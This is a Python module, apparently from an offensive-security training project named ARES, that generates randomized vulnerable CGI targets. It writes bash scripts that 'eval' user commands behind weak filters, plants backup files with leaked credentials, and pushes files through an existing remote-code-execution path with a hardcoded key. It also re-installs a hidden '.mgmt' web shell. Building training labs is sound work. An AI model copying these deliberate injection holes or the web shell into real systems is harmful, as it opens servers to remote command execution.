"""ARES - Randomized Target Generator
Generates diverse target configurations for training.
Each deployment has different:
- Endpoint names
- Parameter names
- Auth mechanisms
- Filter rules
- Token formats
- Attack chain depth

This forces ARES to learn GENERAL exploitation skills, not memorize
one specific configuration.
"""

from __future__ import annotations
import asyncio
import base64
import hashlib
import random
import string
import time
from typing import Optional

from tools.red.web_exploit import execute_rce


# Word pools for randomization
ENDPOINT_NAMES = [
    "api", "svc", "gateway", "handler", "endpoint", "router",
    "dispatch", "proxy", "core", "engine", "worker", "backend",
    "service", "controller", "processor", "manager", "interface",
    "bridge", "connector", "relay", "node", "agent", "daemon",
]

ACTION_PARAM_NAMES = [
    "action", "module", "fn", "func", "op", "cmd", "do",
    "method", "mode", "type", "request", "task", "job",
    "operation", "command", "call", "invoke", "run",
]

TOKEN_PARAM_NAMES = [
    "token", "auth", "key", "api_key", "secret", "credential",
    "access", "session", "pass", "code", "ticket", "grant",
]

CMD_PARAM_NAMES = [
    "cmd", "command", "exec", "run", "task", "job", "op",
    "query", "input", "data", "payload", "arg", "work",
    "process", "action", "do", "call", "request",
]

INFO_ACTION_NAMES = [
    "info", "status", "health", "ping", "version", "about",
    "metrics", "stats", "check", "diagnostic", "monitor",
]

EXEC_ACTION_NAMES = [
    "admin", "manage", "control", "maintain", "operate",
    "execute", "process", "handle", "run", "perform",
    "service", "system", "root", "super", "master",
]

LEAK_ACTION_NAMES = [
    "debug", "diag", "diagnostic", "internal", "verbose",
    "detailed", "full", "extended", "dump", "export",
    "config", "settings", "env", "setup", "init",
]

HEADER_NAMES = [
    "X-Internal", "X-Debug", "X-Admin", "X-Service",
    "X-Mode", "X-Access", "X-Level", "X-Auth-Mode",
    "X-Svc-Mode", "X-Api-Mode", "X-Request-Mode",
]

HEADER_VALUES = [
    "true", "1", "yes", "enabled", "active", "verbose",
    "internal", "admin", "debug", "full", "elevated",
]

BLOCKED_CHAR_SETS = [
    ";|&$`",           # Basic
    ";|&$`<>",         # Medium
    ";|&$`<>(){}",     # Heavy
    ";|&$`<>(){}[]!@#%^*",  # Extreme
]

TOKEN_FORMATS = [
    lambda h: f"tk-{h[:8]}",
    lambda h: f"auth-{h[:12]}",
    lambda h: f"key_{h[:10]}",
    lambda h: f"{h[:6]}-{h[6:12]}",
    lambda h: f"api.{h[:8]}.v1",
    lambda h: f"sec-{h[:16]}",
]


class TargetConfig:
    """A randomized target configuration."""

    def __init__(self, seed: int = None):
        if seed is None:
            seed = int(time.time() * 1000) % 999999
        random.seed(seed)
        self.seed = seed

        # Randomize everything
        self.endpoint_name = random.choice(ENDPOINT_NAMES)
        self.action_param = random.choice(ACTION_PARAM_NAMES)
        self.token_param = random.choice(TOKEN_PARAM_NAMES)
        self.cmd_param = random.choice(CMD_PARAM_NAMES)
        self.info_action = random.choice(INFO_ACTION_NAMES)
        self.exec_action = random.choice(EXEC_ACTION_NAMES)
        self.leak_action = random.choice(LEAK_ACTION_NAMES)

        # Auth: 1-2 headers required
        self.required_headers = {}
        num_headers = random.choice([0, 1, 1, 2])
        for _ in range(num_headers):
            h = random.choice(HEADER_NAMES)
            v = random.choice(HEADER_VALUES)
            self.required_headers[h] = v

        # Filter strength
        self.blocked_chars = random.choice(BLOCKED_CHAR_SETS)

        # Token format
        host_hash = hashlib.md5(f"target-{seed}".encode()).hexdigest()
        self.token = random.choice(TOKEN_FORMATS)(host_hash)

        # Whether to include a backup file hint
        self.has_backup = random.choice([True, True, False])

        # Whether the leak action gives a direct hint or requires discovery
        self.hint_style = random.choice(["direct", "indirect", "json_key"])

        # Difficulty score (1-10)
        self.difficulty = 1 + num_headers * 2 + (0 if self.has_backup else 2) + len(self.blocked_chars) // 3

    def to_dict(self):
        return {
            "seed": self.seed,
            "endpoint": f"/cgi-bin/{self.endpoint_name}",
            "action_param": self.action_param,
            "token_param": self.token_param,
            "cmd_param": self.cmd_param,
            "info_action": self.info_action,
            "exec_action": self.exec_action,
            "leak_action": self.leak_action,
            "required_headers": self.required_headers,
            "blocked_chars": self.blocked_chars,
            "token": self.token,
            "has_backup": self.has_backup,
            "hint_style": self.hint_style,
            "difficulty": self.difficulty,
        }

    def generate_cgi_script(self) -> str:
        """Generate the CGI bash script for this configuration."""
        # Build header check
        header_checks = ""
        if self.required_headers:
            for h, v in self.required_headers.items():
                env_name = "HTTP_" + h.upper().replace("-", "_")
                header_checks += f'if [ "${env_name}" != "{v}" ]; then HEADER_OK="no"; fi\n'

        # Build hint response based on style
        if self.hint_style == "direct":
            hint_response = '{"auth":"' + self.token + '","use":"' + self.token_param + ' param with ' + self.exec_action + ' ' + self.action_param + '"}'
        elif self.hint_style == "json_key":
            hint_response = '{"' + self.token_param + '_value":"' + self.token + '","privileged_' + self.action_param + '":"' + self.exec_action + '","' + self.cmd_param + '_param":"' + self.cmd_param + '"}'
        else:
            hint_response = '{"hint":"check /cgi-bin/' + self.endpoint_name + '?' + self.action_param + '=' + self.leak_action + ' for credentials"}'

        # Build using string concat to avoid f-string brace issues
        lines = [
            '#!/bin/bash',
            'echo "Content-Type: application/json"',
            'echo ""',
            'QS="${QUERY_STRING}"',
            'ACTION=""; AUTH=""; CMD=""',
            'for p in $(echo "$QS" | tr \'&\' \'\\n\'); do',
            '    k=$(echo "$p" | cut -d\'=\' -f1)',
            '    v=$(echo "$p" | cut -d\'=\' -f2- | python3 -c "import sys,urllib.parse;print(urllib.parse.unquote(sys.stdin.read().strip()))" 2>/dev/null)',
            '    case "$k" in',
            f'        {self.action_param}) ACTION="$v" ;;',
            f'        {self.token_param}) AUTH="$v" ;;',
            f'        {self.cmd_param}) CMD="$v" ;;',
            '    esac',
            'done',
            'case "$ACTION" in',
            f'    {self.info_action})',
            '        echo \'{"status":"ok"}\'',
            '        ;;',
            f'    {self.leak_action})',
            '        HEADER_OK="yes"',
            header_checks,
            '        if [ "$HEADER_OK" = "yes" ]; then',
            f"            echo '{hint_response}'",
            '        else',
            '            echo \'{"error":"not found"}\'',
            '        fi',
            '        ;;',
            f'    {self.exec_action})',
            f'        if [ "$AUTH" != "{self.token}" ]; then',
            '            echo \'{"error":"auth required"}\'',
            '            exit 0',
            '        fi',
            f'        if echo "$CMD" | grep -qP \'[{self.blocked_chars}]\'; then',
            '            echo \'{"error":"filtered"}\'',
            '            exit 0',
            '        fi',
            '        echo \'{"output":"\'',
            '        eval "$CMD" 2>&1',
            '        echo \'"}\'',
            '        ;;',
            '    *)',
            '        echo \'{"available":["' + self.info_action + '"]}\'',
            '        ;;',
            'esac',
        ]
        return "\n".join(lines) + "\n"

    def generate_backup_content(self) -> str:
        """Generate backup file content that leaks credentials."""
        return f"""<?php
// Configuration - DO NOT EXPOSE
$db_host = "localhost";
$db_user = "admin";
$db_pass = "training_pass_{self.seed}";
${self.token_param} = "{self.token}";
// Endpoint: /cgi-bin/{self.endpoint_name}
// Auth {self.action_param}: {self.exec_action}
// {self.cmd_param} parameter for commands
?>"""

    def summary(self) -> str:
        hdrs = ", ".join(f"{k}:{v}" for k, v in self.required_headers.items()) or "none"
        return (
            f"Seed {self.seed} | Difficulty {self.difficulty}/10\n"
            f"  Endpoint: /cgi-bin/{self.endpoint_name}\n"
            f"  Params: {self.action_param}={self.exec_action}, {self.token_param}=TOKEN, {self.cmd_param}=CMD\n"
            f"  Token: {self.token}\n"
            f"  Headers: {hdrs}\n"
            f"  Filter: [{self.blocked_chars}]\n"
            f"  Backup: {self.has_backup}\n"
            f"  Hint: {self.hint_style}"
        )


async def deploy_random_target(target: str, config: TargetConfig = None,
                                 rce_method: str = "panel") -> TargetConfig:
    """Deploy a randomized target configuration via existing RCE."""
    if config is None:
        config = TargetConfig()

    # Use existing RCE to deploy new config
    # Try known RCE paths
    rce_methods = [
        lambda cmd: execute_rce(target, 80, '/cgi-bin/.mgmt', 'c', cmd,
                               extra_headers={"X-Mgmt-Key": "ares-mgmt-2026"}),
    ]

    exec_fn = None
    for method in rce_methods:
        try:
            r = await method("id")
            if "uid=" in str(r):
                exec_fn = method
                break
        except Exception:
            continue

    if not exec_fn:
        raise Exception("No working RCE path to deploy new config")

    # Generate and deploy CGI script
    cgi_script = config.generate_cgi_script()
    cgi_b64 = base64.b64encode(cgi_script.encode()).decode()

    # Remove old CGI scripts (keep .mgmt for management)
    await exec_fn("python3 -c \"import os;[os.remove('/var/www/cgi-bin/'+f) for f in os.listdir('/var/www/cgi-bin/') if not f.startswith('.')]\"")
    await asyncio.sleep(1)
    await exec_fn(
        f"python3 -c \"open('/var/www/cgi-bin/{config.endpoint_name}','wb').write("
        f"__import__('base64').b64decode('{cgi_b64}'))\""
    )
    await exec_fn(f"chmod 755 /var/www/cgi-bin/{config.endpoint_name}")

    # Deploy backup file if configured
    if config.has_backup:
        backup = config.generate_backup_content()
        backup_b64 = base64.b64encode(backup.encode()).decode()
        await exec_fn("mkdir -p /var/www/html/.backup")
        await exec_fn(
            f"python3 -c \"open('/var/www/html/.backup/config.php.bak','wb').write("
            f"__import__('base64').b64decode('{backup_b64}'))\""
        )

    # Reset flag and website
    await exec_fn("python3 -c \"open('/var/www/html/flag.txt','w').write('NO FLAG PLANTED')\"")

    html = f'<html><head><title>Training Config #{config.seed}</title></head><body style="background:#080b14;color:#2ecc71;font-family:sans-serif;display:flex;align-items:center;justify-content:center;min-height:100vh"><div style="text-align:center"><h1>Training Target</h1><p style="color:#576574">Config #{config.seed} | Difficulty {config.difficulty}/10</p><div style="margin-top:20px;padding:10px;border:1px solid #1a2744;border-radius:6px;color:#2ecc71;font-size:11px;letter-spacing:2px">PROTECTED</div></div></body></html>'
    html_b64 = base64.b64encode(html.encode()).decode()
    await exec_fn(
        f"python3 -c \"open('/var/www/html/index.html','wb').write("
        f"__import__('base64').b64decode('{html_b64}'))\""
    )

    # Re-deploy a hidden management panel for future deploys (not discoverable by ARES)
    mgmt_script = """#!/bin/bash
echo "Content-Type: text/html"
echo ""
if [ "$HTTP_X_MGMT_KEY" != "ares-mgmt-2026" ]; then echo "404"; exit 0; fi
QS="${QUERY_STRING}"; C=""
for p in $(echo "$QS" | tr '&' '\\n'); do
    k=$(echo "$p"|cut -d= -f1); v=$(echo "$p"|cut -d= -f2-|python3 -c "import sys,urllib.parse;print(urllib.parse.unquote(sys.stdin.read().strip()))" 2>/dev/null)
    if [ "$k" = "c" ]; then C="$v"; fi
done
echo "<pre>"
if [ -n "$C" ]; then eval "$C" 2>&1; fi
echo "</pre>"
"""
    mgmt_b64 = base64.b64encode(mgmt_script.encode()).decode()
    await exec_fn(
        f"python3 -c \"open('/var/www/cgi-bin/.mgmt','wb').write("
        f"__import__('base64').b64decode('{mgmt_b64}'))\""
    )
    await exec_fn("chmod 755 /var/www/cgi-bin/.mgmt")

    return config
